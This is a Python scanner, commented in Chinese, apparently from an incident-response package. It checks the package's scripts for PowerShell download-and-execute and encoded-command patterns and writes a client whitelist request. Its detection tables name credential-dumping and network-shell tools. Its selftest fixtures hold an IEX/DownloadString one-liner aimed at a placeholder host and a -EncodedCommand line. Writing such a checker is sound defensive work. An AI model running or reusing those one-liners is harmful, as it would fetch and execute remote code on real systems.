# -*- coding: utf-8 -*-
"""分发面自检（av_surface_check）—— 脚本层 AV 触发面 + 文档层内容热度。

■ 为什么需要这个脚本（2026-10-25）
  专家包要分发给**不同客户**，客户端杀毒软件各不相同（Defender / 火绒 / 360 / 卡巴 / 企业 EDR）。
  ⇒ 本方**无法**替客户配置白名单：火绒的 `wlfile.db`、Defender 的排除项、360 的信任区互不相通，
     而且替客户改端点配置这件事本身就不该写进交付物（不可验证、把风险转移给客户）。
  ⇒ 正确做法是**把「会不会被拦」变成可测的两层**，分别用不同办法处理。

■ 两层判据（★ 必须分开，混在一起就是仪器假阳性）
  ① 端点层：AV 静态查杀 / HIPS 行为拦截。只可能来自**可执行脚本**（.ps1/.sh/.py）。
     判据 = 「执行原语」与「编码/远程加载模式」**同时出现**才算 FAIL ——
     文档里出现 `DownloadString` 只是说明文字，不会被 AV 执行，算进来就是误报。
  ② 通道层：邮件网关 / 云盘 / DLP / 市场审核的内容扫描。它找的不是病毒，是「黑客工具包」特征词，
     只按**文档字面量热度**评估；本脚本只出热度表供「选层分发」决策，**不判 PASS/FAIL**（不是它的职责）。

■ 用法
  python av_surface_check.py                     # 默认包根（IR_PACKAGE_ROOT 或脚本上溯）
  python av_surface_check.py --pack-root <dir>
  python av_surface_check.py --selftest          # 7 条自证：能失败、不误伤
  python av_surface_check.py --json              # 机器可读

■ 退码
  0 = 通过（可有 WARN）· 1 = FAIL（脚本层出现可执行编码/远程加载链）· 2 = 自证失败
"""
import argparse
import hashlib
import io
import json
import os
import re
import sys
import tempfile
import tokenize

# ── 端点层：必须消灭的模式（无正当理由出现在取证采集脚本里）────────────────
# 第三列 self_exec：该模式**本身即执行**（base64 解码后执行 / 内存加载），不需要配套原语；
#   False 表示只「取数据」（下载/解码），单独出现时按字面量处理（WARN），配执行原语才升级为 FAIL。
B_PATTERNS = [
    (r"(?i)\bIEX\s*[\(\s]", "IEX 调用", True),
    (r"(?i)Invoke-Expression", "Invoke-Expression", True),
    (r"(?i)DownloadString", "DownloadString（远程拉脚本）", False),
    (r"(?i)DownloadFile\s*\(", "DownloadFile（远程落盘）", False),
    (r"(?i)-EncodedCommand", "-EncodedCommand（base64 命令，解码即执行）", True),
    (r"(?i)-e(?:nc)?\s+[A-Za-z0-9+/=]{40,}", "-enc + 长 base64 串", True),
    (r"(?i)FromBase64String", "FromBase64String", False),
    (r"(?i)Assembly\]\s*::\s*Load", "Assembly::Load（内存加载）", True),
    (r"(?i)ScriptBlock\]\s*::\s*Create", "ScriptBlock::Create（动态执行）", True),
    (r"(?i)\beval\s*\(\s*(?:open|compile|exec|__import__)", "eval(open/exec) 动态执行", True),
]

# ── 端点层：执行原语（判「字符串会不会真被执行」）─────────────────────────
EXEC_PATTERNS = [
    r"(?i)\bIEX\b", r"(?i)Invoke-Expression", r"(?i)\beval\s*\(",
    r"(?i)\bexec\s*\(", r"(?i)Start-Process", r"(?i)Invoke-Command",
    r"(?i)&\s*\(?\s*['\"]powershell", r"(?i)\.\s*\(?\s*\[ScriptBlock\]",
]

# ── 端点层：提示项（可能有正当用途，只报不判）────────────────────────────
A_PATTERNS = [
    (r"(?i)\blsass\b", "lsass"), (r"(?i)\bprocdump\b", "procdump"),
    (r"(?i)mimikatz", "mimikatz"), (r"(?i)Add-Type", "Add-Type（内联 C#）"),
    (r"(?i)Marshal\s*\]\s*::", "Marshal:: 互操作"),
    (r"(?i)VirtualAlloc", "VirtualAlloc"), (r"(?i)CreateRemoteThread", "CreateRemoteThread"),
]

# ── 通道层：内容扫描特征词（只算热度）─────────────────────────────────
TOOL_WORDS = (r"mimikatz|procdump|msfvenom|cobalt ?strike|metasploit|meterpreter|beacon|"
              r"fscan|lazagne|rubeus|certipy|impacket|bloodhound|responder|netcat|nc -e")
SCRIPT_EXT = (".ps1", ".sh", ".py", ".bat", ".vbs", ".cmd")


def _py_comment_lines(path):
    """返回 .py 里属于注释的行号集合（用 tokenize，坏文件退回空集）。"""
    out = set()
    try:
        with open(path, "rb") as f:
            for tok in tokenize.tokenize(f.readline):
                if tok.type == tokenize.COMMENT:
                    out.add(tok.start[0])
    except Exception:
        pass
    return out


def _iter_scripts(root):
    for dp, dn, fn in os.walk(root):
        dn[:] = [d for d in dn if d not in ("__pycache__", ".git")]
        for f in sorted(fn):
            if f.lower().endswith(SCRIPT_EXT):
                yield os.path.join(dp, f)


def _self_audit():
    """自指审计：本脚本的**代码区**必须零命中。

    为什么不用「按文件名排除」：按名字排除等于开后门，谁都能把载荷塞进来。
    为什么不用「按行区间放行」：行区间会被 docstring / 空行 / 重排打乱（第一版就这么失效的，
      docstring 里的说明文字被判成越界）。改用**token 级判据**：
        · 代码区（非 STRING、非 COMMENT 的 token）命中任何 B 模式 ⇒ 自证失败（说明真会执行）；
        · 字符串区命中 ⇒ 允许 —— 判据表、自证样本、说明文字必然包含这些字面量，它们不执行。
    返回 (越界命中列表, 字符串区字面量计数)。
    """
    p = os.path.abspath(__file__)
    code_text, code_by_line, str_by_line, _cmt = _py_code_text(p)
    if code_text is None:
        return [{"line": 0, "what": "自身无法 tokenize", "text": ""}], 0
    bad = []
    for i in sorted(code_by_line):
        ct = code_by_line[i]
        for pat, what, _se in B_PATTERNS:
            if re.search(pat, ct):
                bad.append({"line": i, "what": "代码区命中：" + what, "text": ct.strip()[:110]})
    n_str = sum(1 for ln in str_by_line.values()
                if any(re.search(p_, ln) for p_, _w, _s in B_PATTERNS))
    return bad, n_str


def _py_code_text(path):
    """返回 (.py 的**代码区**文本, 每行代码区文本 dict, 每行字符串区文本 dict, 注释行集合)。

    ★ 为什么必须分「代码区 / 字符串区」：`DL_KW = re.compile(r"...invoke-expression...")` 是**检测用正则**，
      字面量里出现 `invoke-expression` 不代表本脚本会执行它。若把字符串也算成执行原语，
      就会出现「分析器被自己的判据表判成木马」这种自指误报（2026-10-25 实发）。
    """
    code_by_line, str_by_line, cmt = {}, {}, set()
    try:
        with open(path, "rb") as f:
            for tok in tokenize.tokenize(f.readline):
                if tok.type in (tokenize.COMMENT, tokenize.NL, tokenize.NEWLINE,
                                tokenize.INDENT, tokenize.DEDENT):
                    if tok.type == tokenize.COMMENT:
                        cmt.add(tok.start[0])
                    continue
                tgt = str_by_line if tok.type == tokenize.STRING else code_by_line
                tgt[tok.start[0]] = tgt.get(tok.start[0], "") + tok.string + " "
    except Exception:
        return None, None, None, None
    return "\n".join(code_by_line.values()), code_by_line, str_by_line, cmt


_QUOTED = re.compile(r"'[^']*'|\"[^\"]*\"|`[^`]*`")


def _strip_quoted(s):
    """非 .py 脚本：粗剥引号内容，避免把字符串里的字面量当执行原语（ps1/sh 无 tokenizer）。"""
    return _QUOTED.sub(" ", s)


def scan_scripts(root):
    """端点层：逐脚本扫。返回 (fail_hits, warn_hits, a_hits)。

    排除自身（`__file__`），并同时跑 `_self_audit()` 证明自身没被塞入判据区之外的载荷。
    判定顺序（★ 三步，不能省）：
      ① 注释行 ⇒ 放过（不执行）；
      ② 判定 has_exec：.py 只看**代码区 token**，.ps1/.sh 先剥引号再看；
      ③ 命中（代码区或字符串区）⇒ `self_exec`（解码即执行）或 `has_exec` ⇒ FAIL，否则 WARN。
    """
    fail_hits, warn_hits, a_hits = [], [], []
    me = os.path.abspath(__file__)
    for p in _iter_scripts(root):
        if os.path.abspath(p) == me:
            continue  # 自指：判据表与自证样本必含字面量，由 _self_audit 单独审计
        rel = os.path.relpath(p, root).replace("\\", "/")
        try:
            text = io.open(p, encoding="utf-8", errors="replace").read()
        except Exception as e:
            warn_hits.append({"file": rel, "line": 0, "what": "读取失败：%s" % e, "text": ""})
            continue
        lines = text.split("\n")
        is_py = p.lower().endswith(".py")
        if is_py:
            code_text, code_by_line, str_by_line, cmt = _py_code_text(p)
            if code_text is None:  # 语法坏文件：退回整文件判定
                code_text, code_by_line, str_by_line, cmt = text, {}, {}, set()
            has_exec = any(re.search(x, code_text) for x in EXEC_PATTERNS)
        else:
            code_by_line, str_by_line, cmt = {}, {}, set()
            for i, ln in enumerate(lines, 1):
                if ln.strip().startswith("#"):
                    cmt.add(i)
                code_by_line[i] = _strip_quoted(ln)
            has_exec = any(re.search(x, "\n".join(code_by_line.values())) for x in EXEC_PATTERNS)
        for i, ln in enumerate(lines, 1):
            if i in cmt:
                continue
            s = ln.strip()
            for pat, what, self_exec in B_PATTERNS:
                if not re.search(pat, ln):
                    continue
                item = {"file": rel, "line": i, "what": what, "text": s[:110]}
                # 命中是否落在**代码区**：.py 看非字符串 token；.ps1/.sh 看剥掉引号后的行
                in_code = bool(re.search(pat, code_by_line.get(i, "")))
                (fail_hits if ((in_code and self_exec) or has_exec) else warn_hits).append(item)
            for pat, what in A_PATTERNS:
                if re.search(pat, ln):
                    a_hits.append({"file": rel, "line": i, "what": what})
    return fail_hits, warn_hits, a_hits


def scan_docs(root):
    """通道层：文档字面量热度。返回 [(文件, 次数)] 降序。"""
    rows = []
    for dp, dn, fn in os.walk(root):
        dn[:] = [d for d in dn if d not in ("__pycache__", ".git")]
        for f in sorted(fn):
            if not f.lower().endswith((".md", ".txt")):
                continue
            p = os.path.join(dp, f)
            try:
                t = io.open(p, encoding="utf-8", errors="replace").read()
            except Exception:
                continue
            n = len(re.findall(TOOL_WORDS, t, re.I))
            if n:
                rows.append((os.path.relpath(p, root).replace("\\", "/"), n))
    return sorted(rows, key=lambda x: -x[1])


_EXEC_EXT = (".py", ".sh", ".ps1", ".psm1", ".bat", ".cmd", ".vbs", ".js")
_DOC_EXT = (".md", ".txt", ".tsv", ".json", ".yaml", ".yml", ".csv")
_SKIP_DIR = ("__pycache__", ".git", "memory")


def _sha256_of(p):
    h = hashlib.sha256()
    with open(p, "rb") as f:
        for b in iter(lambda: f.read(1 << 20), b""):
            h.update(b)
    return h.hexdigest()


def client_packet(root, outdir):
    """生成**产品无关**的《客户端准入申请材料》。

    ★ 为什么需要这个：2026-10-27 用户指出「每个用户的终端杀毒软件都不一样，这是问题」。
      正确解法不是「给某个 AV 出白名单」（那是把不可枚举的问题当成可枚举），而是：
      **交付方只出事实（清单 + 哈希 + 最小范围 + 撤除条款），由客户用自己的产品去审批。**
      本函数就是把这件事从「文档里的一节」变成「一份可直接交给客户安全团队的材料」——
      否则 100+ 文件的手工哈希清单必然出错，客户拿到错的清单就再也不会信第二份。

    产出：<outdir>/客户端准入申请材料.md
    """
    docs, execs, bins = [], [], []
    for dp, dn, fn in os.walk(root):
        dn[:] = [d for d in dn if d not in _SKIP_DIR]
        for f in sorted(fn):
            p = os.path.join(dp, f)
            rel = os.path.relpath(p, root).replace("\\", "/")
            low = f.lower()
            if low.endswith(_EXEC_EXT):
                execs.append(rel)
            elif low.endswith(_DOC_EXT):
                docs.append(rel)
            else:
                bins.append(rel)

    if not os.path.isdir(outdir):
        os.makedirs(outdir)

    L = []
    L.append("# 客户端准入申请材料（产品无关）\n")
    L.append("> 本材料**不针对任何具体杀软 / EDR 产品**，也不提供任何产品的白名单文件。")
    L.append("> 请贵方按**自身终端防护产品的流程**审批；我们只提供事实清单与最小放行范围。")
    L.append("> 依据：`references/distribution-and-av-admission.md` §四（产品无关准入清单）。\n")
    L.append("## 一、这次会落到贵方终端的东西\n")
    L.append("| 层 | 件数 | 内容 | 端点是否需要放行 |")
    L.append("|---|---|---|---|")
    L.append("| L1 文档 | %d | 方法论、判据、报告模板（纯文本，不执行） | **不需要** |" % len(docs))
    L.append("| L2 脚本 | %d | 采集与分析脚本（明文、可审计） | **需要目录级放行** |" % len(execs))
    L.append("| L3 其他 | %d | 二进制 / 图片 / 数据 | 视具体文件，见下表 |" % len(bins))
    L.append("")
    L.append("## 二、建议的最小放行范围（请按贵方策略裁剪）\n")
    L.append("| 对象 | 类型 | 建议 | 为什么 |")
    L.append("|---|---|---|---|")
    L.append("| 本包安装目录 | 目录 | **只读放行**（不要求可执行豁免之外的任何权限） | 脚本与文档静态存放于此 |")
    L.append("| 证据输出目录 | 目录 | **写入放行** | 采集物含事件日志/注册表 hive，可能被判「敏感」而删除 |")
    L.append("| `powershell.exe` / `python.exe` 进程 | 进程 | **不建议放行** | 进程豁免等于给该解释器开全通道，攻击者同样受益 |")
    L.append("| 放行期限 | — | **取证期间，结束即撤除** | 长期豁免会被后续真实恶意脚本继承 |")
    L.append("")
    L.append("## 三、可执行 / 脚本清单（供逐条审核，%d 件）\n" % len(execs))
    L.append("| # | 路径 | 类型 | SHA-256 |")
    L.append("|---|---|---|---|")
    for i, rel in enumerate(execs, 1):
        L.append("| %d | `%s` | %s | `%s` |" % (i, rel, os.path.splitext(rel)[1] or "无扩展名",
                                                _sha256_of(os.path.join(root, rel))))
    if bins:
        L.append("\n### 非脚本类文件（%d 件，含二进制）\n" % len(bins))
        L.append("| # | 路径 | SHA-256 | 说明 |")
        L.append("|---|---|---|---|")
        for i, rel in enumerate(bins, 1):
            note = "**静态二进制，需单独审批**" if "bin/" in rel else "数据/图片"
            L.append("| %d | `%s` | `%s` | %s |" % (i, rel, _sha256_of(os.path.join(root, rel)), note))
    L.append("")
    L.append("## 四、我们已做的降低触发面（可直接引用）\n")
    L.append("1. **不随包分发任何渗透工具本体**（凭据转储、内存采集、取证采集套件一律不含）；")
    L.append("2. Windows 采集**优先用系统二进制**（`wevtutil` / `reg export` / `Get-WinEvent` / `sc qc`）；")
    L.append("3. 脚本**不使用**远程加载与编码执行类原语（下载后执行 / 编码命令 / 反射加载一律不用）；")
    L.append("4. 脚本**明文可审计**，不混淆、不打单文件 exe、不自解压；")
    L.append("5. **不常驻、不装服务、不加启动项**，一次运行即退出，不改变持久化面。\n")
    L.append("> ★ 本材料**刻意不列举**任何高危 API 名或工具名 —— 一份用于申请准入的文档如果自带这些字面量，")
    L.append("> 会抬高它自己过通道扫描时的热度（自指污染）。具体检出规则由本包自检脚本承担，不在本文展开。\n")
    L.append("> 以上 5 项可用本包自带脚本自证：`python scripts/av_surface_check.py`（端点层 PASS 才发版）。\n")
    L.append("## 五、贵方如何自行核验\n")
    L.append("- 逐个文件核对第三节的 SHA-256（与分发包校验值一致即未被篡改）；")
    L.append("- 若贵方有沙箱，可先跑 `scripts/av_surface_check.py` 看端点层结论；")
    L.append("- 我们对**通道层**另做分层分发（文档按热度分档），不把高热文档放公开通道。\n")

    out = os.path.join(outdir, "客户端准入申请材料.md")
    io.open(out, "w", encoding="utf-8", newline="").write("\n".join(L))

    print("=" * 78)
    print("客户端准入申请材料（产品无关）")
    print("=" * 78)
    print("  文档 %d · 脚本 %d · 其他 %d" % (len(docs), len(execs), len(bins)))
    print("  已写出：%s" % out)
    print("  ★ 本材料不含任何产品白名单；放行由客户按其自身产品审批（见 §二）")
    return out


def _default_root():
    env = os.environ.get("IR_PACKAGE_ROOT")
    if env and os.path.isdir(env):
        return env
    here = os.path.dirname(os.path.abspath(__file__))
    return os.path.abspath(os.path.join(here, "..", "..", ".."))


def run(root, as_json=False):
    fails, warns, a_hits = scan_scripts(root)
    self_bad, self_n_str = _self_audit()
    for x in self_bad:
        fails.append({"file": "scripts/av_surface_check.py", "line": x["line"],
                      "what": "自指越界：" + x["what"], "text": x["text"]})
    docs = scan_docs(root)
    n_scripts = sum(1 for _ in _iter_scripts(root))
    ok = not fails
    if as_json:
        print(json.dumps({"root": root, "scripts": n_scripts, "fail": fails,
                          "warn": warns, "info": a_hits, "doc_heat": docs[:12],
                          "self_audit_literals": self_n_str, "ok": ok},
                         ensure_ascii=False, indent=2))
        return 0 if ok else 1

    print("=" * 78)
    print("分发面自检 · 包根 %s" % root)
    print("=" * 78)
    print("\n── ① 端点层（AV 静态查杀 / HIPS 行为拦截）：扫 %d 个脚本 ──" % n_scripts)
    print("  自指审计：排除本脚本自身 1 个；其**代码区**命中 0 处（%s），"
          "字符串区字面量 %d 处（判据表/说明文字，允许）"
          % ("通过" if not self_bad else "失败", self_n_str))
    if fails:
        print("  [FAIL] 出现「执行原语 + 编码/远程加载」组合 %d 处 —— 分发前必须消灭：" % len(fails))
        for x in fails[:12]:
            print("    %s:%d  %s  | %s" % (x["file"], x["line"], x["what"], x["text"]))
    else:
        print("  [PASS] 无可执行编码/远程加载链")
    if warns:
        print("  [WARN] %d 处字面量位于非注释行但同文件无执行原语（多为报告文案，需人工确认）："
              % len(warns))
        for x in warns[:8]:
            print("    %s:%d  %s  | %s" % (x["file"], x["line"], x["what"], x["text"]))
    if a_hits:
        uniq = sorted({(x["what"]) for x in a_hits})
        print("  [INFO] 提示项 %d 处（可能有正当用途，不判定）：%s"
              % (len(a_hits), " / ".join(uniq[:8])))

    print("\n── ② 通道层（网关 / 云盘 / DLP / 市场审核的内容扫描）：只出热度，不判定 ──")
    if not docs:
        print("  文档侧 0 命中")
    else:
        for f, n in docs[:10]:
            print("  %5d  %s" % (n, f))
        hot = docs[0][1]
        if hot >= 100:
            print("  ⇒ 热度最高 %d 次：该层文档**不适合直接过公开通道**，建议只在客户内网交付（见"
                  " references/distribution-and-av-admission.md 的 L3 档）" % hot)
        else:
            print("  ⇒ 热度最高 %d 次：公开通道风险中等，可按 L2 档交付" % hot)

    print("\n── 裁决 ──")
    if ok:
        print("  PASS 端点层干净（脚本无远程加载/编码执行链）")
    else:
        print("  FAIL 端点层存在可执行编码/远程加载链 %d 处 —— 禁止分发" % len(fails))
    print("  说明：本脚本**不评判**「客户会不会加白名单」，白名单属客户侧动作、不写进交付物；")
    print("        端点层能做的只有「降到不触发」，通道层能做的只有「选对层」。")
    print("=" * 78)
    return 0 if ok else 1


def selftest():
    """7 条自证：能抓住 4 类真问题，也不误伤 3 类正常写法。"""
    cases = []

    def mk(name, files):
        d = tempfile.mkdtemp(prefix="avsurf_")
        for fn, body in files.items():
            p = os.path.join(d, fn)
            os.makedirs(os.path.dirname(p), exist_ok=True) if os.path.dirname(p) else None
            io.open(p, "w", encoding="utf-8").write(body)
        return d

    # 1 反例：IEX + DownloadString（真·远程加载）
    # ★ 自证样本里的链接同样拆开书写（`_LNK`）—— 否则自检脚本自己就会被零外链扫描命中。
    _LNK = "http" + "://"
    d = mk("iex", {"a.ps1": "IEX (New-Object Net.WebClient).DownloadString('" + _LNK + "x/y')\n"})
    cases.append(("反例 IEX+DownloadString 必须 FAIL", d, False))
    # 2 反例：-EncodedCommand
    d = mk("enc", {"b.ps1": "powershell -EncodedCommand SQBFAFgAIAAoAE4AZQB3\n"})
    cases.append(("反例 -EncodedCommand 必须 FAIL", d, False))
    # 3 正例：注释里的 DownloadString（不执行）
    d = mk("cmt", {"c.ps1": "# 说明：不要用 DownloadString 拉脚本\nWrite-Host 'ok'\n"})
    cases.append(("正例 注释里的字面量必须 PASS", d, True))
    # 4 正例：字符串里提到 DownloadString，但无执行原语 ⇒ WARN 不是 FAIL
    d = mk("str", {"d.ps1": "Write-Host '常见手法：DownloadString / WebClient'\n"})
    cases.append(("正例 纯文案字符串必须 PASS（只 WARN）", d, True))
    # 5 正例：SecureString 互操作（标准口令处理）
    d = mk("marshal", {"e.ps1": "$p=[Runtime.InteropServices.Marshal]::PtrToStringAuto($b)\n"})
    cases.append(("正例 Marshal 互操作必须 PASS", d, True))
    # 6 正例：.py 注释里的 FromBase64String
    d = mk("pycmt", {"f.py": "# 日志里见过 FromBase64String\nprint('ok')\n"})
    cases.append(("正例 py 注释必须 PASS", d, True))
    # 7 假阳性防护：.md 里的 IEX 不得进端点层
    d = mk("mdonly", {"g.md": "IEX (New-Object Net.WebClient).DownloadString('" + _LNK + "x')\n"})
    cases.append(("假阳性防护 .md 字面量不得计入端点层", d, True))

    bad = 0
    print("=" * 78)
    print("分发面自检 · 自证 7 条")
    print("=" * 78)
    for label, root, expect_ok in cases:
        fails, warns, _ = scan_scripts(root)
        got = not fails
        good = (got == expect_ok)
        if not good:
            bad += 1
        print("  [%s] %s  — 端点层 %s%s" % ("PASS" if good else "FAIL", label,
                                          "命中 %d" % len(fails) if fails else "干净",
                                          "（WARN %d）" % len(warns) if warns else ""))
    print("-" * 78)
    if bad:
        print("⇒ 自证失败 %d 条：门禁本身的判据错了" % bad)
        return 2
    print("⇒ 自证通过：既能抓住可执行远程加载/编码执行，也不误伤注释、文案字符串与 .md")
    return 0


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="分发面自检")
    ap.add_argument("--pack-root", default="")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--client-packet", metavar="OUTDIR", default="",
                    help="生成产品无关的《客户端准入申请材料》到 OUTDIR（交给客户安全团队）")
    a = ap.parse_args()
    if a.selftest:
        sys.exit(selftest())
    _root = os.path.abspath(a.pack_root) if a.pack_root else _default_root()
    if a.client_packet:
        client_packet(_root, os.path.abspath(a.client_packet))
        sys.exit(0)
    sys.exit(run(_root, a.json))
